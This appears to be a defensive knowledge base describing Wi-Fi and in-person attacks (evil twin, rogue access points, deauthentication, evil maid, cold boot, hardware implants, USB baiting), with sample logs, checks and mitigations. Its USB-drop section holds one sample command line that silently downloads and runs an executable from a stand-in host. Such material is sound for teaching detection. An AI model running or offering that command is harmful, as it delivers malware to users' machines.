# Wi-Fi, and attacks in person

reviewed: 2026-12-23

## evil-twin
attack: T1557.004
tools: WiFi Pineapple, airgeddon
events: ref-network-telemetry-packet-capture-and-wireshark
links: fundamentals-wifi-vpn, fundamentals-wifi-and-vpn-8021x-eap-radius, attack-wi-fi-deauthentication, attack-rogue-access-point, attack-on-path-attack
source: MITRE ATT&CK, Evil Twin | https://attack.mitre.org/techniques/T1557/004/
source: Kismet, its list of alerts | https://github.com/kismetwireless/kismet/blob/master/conf/kismet_alerts.conf
source: Microsoft, signing in to a network with EAP | https://learn.microsoft.com/en-us/windows-server/networking/technologies/extensible-authentication-protocol/network-access

The attacker sets up a Wi-Fi network with the same name as one you trust. Your phone or laptop sees a name it knows, with a strong signal, and joins.

A network's name proves nothing, as anybody can use it. On an open network, or one that asks for a work password without checking who is asking, the attacker gets the traffic or the password.

### Steps
who: you = Your laptop | looks for "CorpWiFi" | laptop
who: twin = Attacker's box | also called "CorpWiFi" | tower
who: ap = Real access point | further away | tower

twin > you: "I am CorpWiFi"
A small box in a bag or a parked car sends out the name.
log: twin | Kismet alert, APSPOOF | by a Wi-Fi sensor
then: Kismet raises this when a network uses your name from a card you have not listed. You must give it your list first.

twin > ap: Knock people off the real one
Forged messages tell laptops to disconnect, so that they look for the network again.
log: ap | Kismet alert, DEAUTHFLOOD | by a Wi-Fi sensor
then: Not always used. A stronger signal is often enough.

you > twin: Join, and sign in
Laptops do this without asking. If yours does not check the network's certificate, it hands over your name and a scrambled password.
quiet: Your own access points and sign-in servers never see it. That gap is what makes this hard to notice.

twin > you: "The Wi-Fi password has changed"
A sign-in page may appear, asking for more.
quiet: Ask people what they saw. A page asking for a work password on Wi-Fi is worth a report.

### Check
- Walk the building with a laptop or a phone app, and compare each network's card number (BSSID) with your list.
- Look at a laptop's own Wi-Fi history for a card you do not own.
- Change the passwords of anyone who joined, and look for sign-ins with them.

### Normal
Big offices have dozens of access points with one name, each with its own card number. Keep the list up to date when one is replaced.

### Stop
- Use certificates for work Wi-Fi (EAP-TLS), and set laptops to check the server's certificate. There is then no password to steal.
- Send that setting out from your device management, so nobody has to choose.
- Delete old networks from laptops, and turn off joining open ones by itself.

### Find
Wi-Fi history | netsh wlan show wlanreport | Windows | command | Makes a web page of the last three days.
Networks in range | netsh wlan show networks mode=bssid | Windows | command | One name can have many card numbers. Each should be yours.
Saved networks | netsh wlan show profiles | Windows | command | What this laptop will join without asking.

## rogue-access-point
attack: T1200
events: ref-network-telemetry-zeek
links: fundamentals-wifi-vpn, service-dhcp, attack-evil-twin, attack-hardware-implant
source: Meraki, Air Marshal | https://documentation.meraki.com/Wireless/Operate_and_Maintain/User_Guides/Monitoring_and_Reporting/Air_Marshal
source: Juniper, 802.1X on switches | https://www.juniper.net/documentation/us/en/software/junos/user-access/topics/topic-map/802-1x-authentication-switching-devices.html
source: MITRE ATT&CK, Hardware Additions | https://attack.mitre.org/techniques/T1200/
source: Zeek, the DHCP log | https://docs.zeek.org/en/master/scripts/base/protocols/dhcp/main.zeek.html

Somebody plugs their own Wi-Fi box into your network. Anyone in range can now get in through it, from the car park or the flat next door.

Most are put there by staff who wanted a better signal, with no harm meant. The hole is the same either way, because the box skips every check your own Wi-Fi makes.

### Steps
who: who = Somebody | carrying a small box | user
who: sw = Socket in the wall | leads to your network | switch
who: ap = Rogue access point | now part of it | tower
who: me = Attacker | sitting outside | laptop

who > sw: Plug it in
A meeting room or a spare desk will do.
log: sw | Zeek dhcp.log | on your network
mac = 50:c7:bf:3a:90:11 ! The first half of the number tells you the maker. This one makes home routers.
host_name = Archer_C7 ! A model of home router, on an office network.
assigned_addr = 10.0.4.171

ap > me: Send out a network
It may have no name, or something dull like "HP-Print-22".
quiet: Only something that listens to the air will notice. Many business access points can do this for you.

me > ap: Join from outside
The attacker is on your network without entering the building.
log: sw | Zeek conn.log | on your network
id.orig_h = 10.0.4.171 ! Many home routers hide everybody behind their own address, so all of the traffic seems to come from the box.

### Check
- Ask the switch which port that card number is on, then follow the cable.
- Check whether a network on the air is also on your wires. Meraki calls this "rogue SSID seen on LAN".
- Keep the box switched off, and look at its settings and labels before you throw it away.

### Normal
Neighbours' networks, phones sharing a connection and wireless printers fill the air in any office. They matter only if they are joined to your wires.

### Stop
- Make sockets ask for a certificate before they work, using 802.1X.
- Turn off sockets in public places, such as reception and meeting rooms.
- Give people Wi-Fi that works, so that they have no reason to bring their own.

### Find
New equipment on the wires | dhcp.log, grouped by the first half of mac | Network | log | Look for makers of home routers.
Which port is it on? | show mac address-table address 50c7.bf3a.9011 | Network | command | On Cisco switches. Other makers have something close to it.

## wi-fi-deauthentication
attack: T1498
tools: aireplay-ng, mdk4
events: ref-network-telemetry-packet-capture-and-wireshark
links: fundamentals-wifi-and-vpn-authentication-and-association, attack-evil-twin, artefact-wi-fi-profiles
source: Kismet, its list of alerts | https://github.com/kismetwireless/kismet/blob/master/conf/kismet_alerts.conf
source: Wi-Fi Alliance, WPA3 and protected management frames | https://www.wi-fi.org/news-events/newsroom/wi-fi-alliance-introduces-wi-fi-certified-wpa3-security
source: MITRE ATT&CK, Network Denial of Service | https://attack.mitre.org/techniques/T1498/

A Wi-Fi network can tell a device to disconnect. On older networks that message is not protected, so an attacker can send it in the network's name.

People lose their Wi-Fi for as long as the attacker likes. It is also used to make devices join again, so that the attacker can record the greeting and guess the password from it.

### Steps
who: me = Attacker | within range | laptop
who: pc = Laptop | connected and working | laptop
who: ap = Access point | the real network | tower

me > pc: "Goodbye", signed as the network
The message carries the network's card number. The laptop has no way to tell that it is false.
log: pc | Kismet alert, DEAUTHFLOOD | by a Wi-Fi sensor
then: It means forged goodbyes aimed at a network that does not protect them. One sent to everybody at once is BCASTDISCON.

pc > ap: Join again
The laptop drops off, then tries to come straight back.
quiet: Your access point writes that the laptop left and returned. By the dozen, within a minute, that is the sign.

me > me: Record the greeting
With WPA2 and a shared password, those few messages are enough to test guesses against, at home, for as long as they like.
quiet: Listening to the air leaves no trace at all.

### Check
- See if everybody in one spot drops at the same time. That points to someone nearby.
- Capture the air and look at the strength of the goodbye messages. Forged ones come from a different distance.
- If you use a shared password, change it.

### Normal
Networks do send real goodbyes, when an access point restarts or has too many devices. They are few, and they come from one access point.

### Stop
- Turn on Protected Management Frames (802.11w), which makes the forged message fail. WPA3 always uses it.
- Move to WPA3, or to a separate sign-in for each person.
- Until then, make the shared password long and random, so that recorded greetings are no use.

### Find
Goodbye messages | wlan.fc.type_subtype == 0x000c | Network | command | A display filter for Wireshark. 0x000a is the other kind.
Is protection on? | netsh wlan show interfaces | Windows | command | Shows whether the laptop is using WPA2 or WPA3.

## evil-maid
attack: T1542.003
events: ref-windows-windows-event-logs-and-audit-policy
links: attack-bootkit, attack-cold-boot-attack, attack-hardware-implant, fundamentals-power-on-and-sign-in-tpm-measured-boot-and-secure-boot
source: Bruce Schneier, "Evil Maid" attacks | https://www.schneier.com/blog/archives/2009/10/evil_maid_attac.html
source: Microsoft, BitLocker countermeasures | https://learn.microsoft.com/en-us/windows/security/operating-system-security/data-protection/bitlocker/countermeasures
source: Microsoft, when BitLocker asks for the recovery key | https://learn.microsoft.com/en-us/windows/security/operating-system-security/data-protection/bitlocker/recovery-overview

You leave a laptop in a hotel room. Somebody with a few minutes alone changes how it starts, and puts it back. The next time you type your password, they have it.

The disk may be encrypted, but the small program that asks for the password cannot be. That is the part they swap. Their second visit collects the prize.

### Steps
who: you = Traveller | at dinner | user
who: me = Attacker | in the room | user
who: pc = Laptop | switched off, disk encrypted | laptop

me > pc: Start it from a USB stick
They replace the program that asks for the disk's password with one that also writes it down.
quiet: Windows is not running, so nothing is recorded. If start-up is locked to the disk, this step fails.

me > pc: Shut it down, and leave
It looks as it did before.
quiet: Tamper-evident seals over the screws show if it was opened. Nothing shows if it was only switched on.

you > pc: Type the password
It works as always, but the password is now stored on the laptop or sent out over the internet.
quiet: One clue may appear here. A laptop with a TPM can notice the change, and Windows will ask for the 48-digit recovery key instead.

me > pc: Come back for it
The attacker takes the laptop, or copies the disk, and opens it with the password.
quiet: By now it seems to be a simple theft.

### Check
- Treat an unexpected request for the recovery key as a warning. Ask where the laptop has been before you read out the key.
- Compare the start-up files with those of the same model, from another computer.
- If in doubt, do not type anything into it. Keep it switched off and hand it over.

### Normal
Firmware updates and changed settings also make Windows ask for the recovery key. You should be able to find the update that did it.

### Stop
- Use BitLocker with a PIN as well as the TPM, so a changed start-up will not unlock.
- Keep Secure Boot on, set a firmware password, and allow start-up from the inside disk only.
- Take the laptop with you. For risky trips, lend people one with nothing on it.

### Find
How is the disk protected? | manage-bde -protectors -get C: | Windows | command | "TPM And PIN" is what you want. "TPM" alone is weaker.
Requests for the recovery key | Microsoft-Windows-BitLocker/BitLocker Management | Windows | log | Also look at who read the key in Entra ID or Active Directory.

## cold-boot-attack
events: ref-windows-rammap-and-vmmap
links: attack-evil-maid, artefact-process-memory-and-proc-environment-data
source: Princeton, "Lest We Remember" | https://www.usenix.org/legacy/event/sec08/tech/full_papers/halderman/halderman_html/index.html
source: Microsoft, BitLocker countermeasures | https://learn.microsoft.com/en-us/windows/security/operating-system-security/data-protection/bitlocker/countermeasures

A computer's memory does not go blank the moment the power is cut. It fades over seconds, and more slowly when it is cold. The attacker restarts the laptop quickly and reads what is left.

While a laptop is on or asleep, the key to its encrypted disk is in that memory. With the key, the encryption is no use.

### Steps
who: pc = Laptop | asleep, not switched off | laptop
who: ram = Memory | holds the disk's key | key
who: me = Attacker | has taken the laptop | user

me > pc: Take it while it is on
Closing the lid is not switching it off. In sleep, the memory stays powered.
quiet: There is nothing to log. This is a stolen laptop, so far.

me > ram: Cool the memory
An upside-down can of compressed air is enough. With that, the Princeton team usually lost less than 1% of the memory after ten minutes without power.
quiet: Physical tricks leave no records.

me > ram: Cut the power and start a tiny system
A small program on a USB stick copies the memory before it fades.
quiet: Windows never shut down, so its last log entry is an ordinary one.

ram > me: Find the key
The key has a shape that a program can search for. The disk then opens.
quiet: The only defence was in place beforehand, or it was not.

### Check
- Find out if the laptop was on, asleep, or off when it was lost. Off for more than a few minutes is safe from this.
- Look up how its disk was protected, using your device management.
- If it was asleep and had no PIN, treat everything on it as read. Change the passwords and end the sessions.

### Normal
Nobody opens a laptop and freezes its memory by accident. This is rare, and it is aimed at people worth the trouble.

### Stop
- Set laptops to hibernate, not sleep, when the lid is shut. Hibernating clears the memory.
- Require a PIN before Windows starts, so the key is not loaded until somebody types it.
- Choose laptops with memory soldered to the board and with memory encryption, which make this much harder.

### Find
Does it sleep or hibernate? | powercfg /a | Windows | command | Lists what the laptop can do.
What does the lid do? | powercfg /q SCHEME_CURRENT SUB_BUTTONS | Windows | command | 2 means hibernate and 1 means sleep.
Encrypted disk on Linux | cryptsetup status and systemctl hibernate | Linux | command | The key stays in memory as long as the disk is unlocked.

## hardware-implant
attack: T1200
tools: Bash Bunny, LAN Turtle
events: ref-network-telemetry-zeek
links: attack-usb-drop-and-baiting, attack-rogue-access-point, attack-evil-maid
source: MITRE ATT&CK, Hardware Additions | https://attack.mitre.org/techniques/T1200/
source: Microsoft, event 6416 | https://learn.microsoft.com/en-us/previous-versions/windows/it-pro/windows-10/security/threat-protection/auditing/event-6416
source: Microsoft, Kernel DMA Protection | https://learn.microsoft.com/en-us/windows/security/hardware-security/kernel-dma-protection-for-thunderbolt
source: Zeek, the DHCP log | https://docs.zeek.org/en/master/scripts/base/protocols/dhcp/main.zeek.html

A small device is hidden where it can listen or act: between the keyboard and the computer, behind a printer, or in a cable. The attacker talks to it later, from far away.

No software on the computer needs to be broken. Some of these devices are invisible to Windows, so the only way to find them is to look with your eyes.

### Steps
who: me = Visitor | says they are fixing a printer | user
who: box = Small device | the size of a plug | sensor
who: net = Your network | gives it an address | switch
who: far = Attacker | at home | laptop

me > box: Fit it in a minute
It goes behind the printer, between the cable and the wall.
quiet: Your visitors' book and door records may be all you have.

box > net: Ask for an address
It joins like any other computer. The careful ones copy the printer's card number.
log: net | Zeek dhcp.log
mac = b8:27:eb:41:0d:9f ! The first half belongs to Raspberry Pi. Nobody here should have one.
host_name = kali ! Careless, but it does happen.
assigned_addr = 10.0.4.188

box > far: Call home
It opens an encrypted line outwards, or uses its own mobile connection.
log: net | Zeek conn.log
id.orig_h = 10.0.4.188
id.resp_h = 203.0.113.99
duration = 86390.4 ! A single connection, open all day.
then: If it has its own SIM card, you will see nothing at all.

me > me: Or: a keyboard cable that remembers
A key logger sits between the keyboard and the computer, and stores what is typed.
quiet: Windows sees only the keyboard. Look behind the desk.

### Check
- Follow the cable from the switch port to the end, and look at everything in between.
- Compare the desk with a photograph, or with the one beside it. An extra plug stands out.
- Leave it where it is until someone has taken photographs, and wear gloves if the police may be involved.

### Normal
Docks, adaptors and small computers behind screens are everywhere. Label the ones that are yours.

### Stop
- Make sockets ask for a certificate, so that an unknown box gets no address.
- Walk visitors to and from the thing they came to fix.
- Turn on Kernel DMA Protection, which stops devices reading memory through a Thunderbolt socket.

### Find
Devices added to a computer | Security log, event 6416 | Windows | log | Needs the Audit PNP Activity setting. Shows a network adaptor or a second keyboard.
USB history | HKLM\SYSTEM\CurrentControlSet\Enum\USB | Windows | registry | Every USB device this computer has met.
What is plugged in | lsusb and lspci | Linux | command | Compare with another computer of the same model.

## usb-drop-and-baiting
attack: T1091, T1674
tools: USB Rubber Ducky
events: sysmon-1, evt-4688
links: attack-hardware-implant, attack-powershell-abuse
source: University of Illinois and others, the USB study | https://elie.net/publication/users-really-do-plug-in-usb-drives-they-find
source: Microsoft, event 6416 | https://learn.microsoft.com/en-us/previous-versions/windows/it-pro/windows-10/security/threat-protection/auditing/event-6416
source: MITRE ATT&CK, FIN7 | https://attack.mitre.org/groups/G0046/
source: Hak5, the USB Rubber Ducky | https://docs.hak5.org/hak5-usb-rubber-ducky
source: Microsoft, controlling which devices can be installed | https://learn.microsoft.com/en-us/windows/client-management/client-tools/manage-device-installation-with-group-policy

A USB stick is left in the car park, or sent in the post as a gift. Somebody plugs it in to see what is on it, and that is all the attacker needs.

It works more often than you would think. Researchers dropped 297 sticks around a university, and people opened files on at least 45% of them. Some sticks are really tiny keyboards, which type commands by themselves.

### Steps
who: me = Attacker | leaves it behind | user
who: you = m.ortiz | curious, or kind | user
who: pc = Work laptop | trusts keyboards | laptop
who: c2 = Attacker's server | waits for a call | server

me > you: "Salaries 2027"
A label makes it hard to resist. Many people only want to find the owner.
quiet: Nothing has touched a computer yet. A member of staff who hands it in is your best sensor.

you > pc: Plug it in
Windows sees two things: a disk, and a keyboard.
log: pc | Security log, event 6416 | on the laptop
Class Name = Keyboard ! A memory stick has no keys.
Device ID = HID\VID_F000&PID_FF03\7&2A1B&0&0000
Device Name = HID Keyboard Device
then: Needs the Audit PNP Activity setting.

pc > pc: Type at great speed
The "keyboard" opens the Run box and types a command, faster than any person.
log: pc | Security log, event 4688 | on the laptop
New Process Name = C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe
Creator Process Name = C:\Windows\explorer.exe ! It looks as if the person typed it.
Process Command Line = powershell -w h iwr https://files.example/u -OutFile $env:TEMP\u.exe; & $env:TEMP\u.exe

pc > c2: Fetch the rest
From here it is an ordinary infection.
log: pc | Sysmon log, event 3 | on the laptop
Image = C:\Users\m.ortiz\AppData\Local\Temp\u.exe
DestinationIp = 198.51.100.73
DestinationPort = 443

### Check
- Put the time of the new device beside the first strange program. Seconds apart means that the device did it.
- Ask what else the person opened, and thank them for telling you.
- Look for the same device number on other computers, as attackers rarely leave just one.

### Normal
People plug in keyboards, headsets and phones all day. A new keyboard and a new disk in the same second is what to look for.

### Stop
- Block USB storage for those who do not need it, and allow only known devices.
- Turn on the attack surface reduction rule that stops untrusted programs from running off a USB stick.
- Give people somewhere easy to hand in what they find, and never punish them for asking.

### Find
Disks that were plugged in | HKLM\SYSTEM\CurrentControlSet\Enum\USBSTOR | Windows | registry | Make, model and serial number.
When it was first seen | C:\Windows\INF\setupapi.dev.log | Windows | path | A plain text file. Search for the serial number.
Commands typed in the Run box | HKCU\Software\Microsoft\Windows\CurrentVersion\Explorer\RunMRU | Windows | registry | Often still holds what the false keyboard typed.
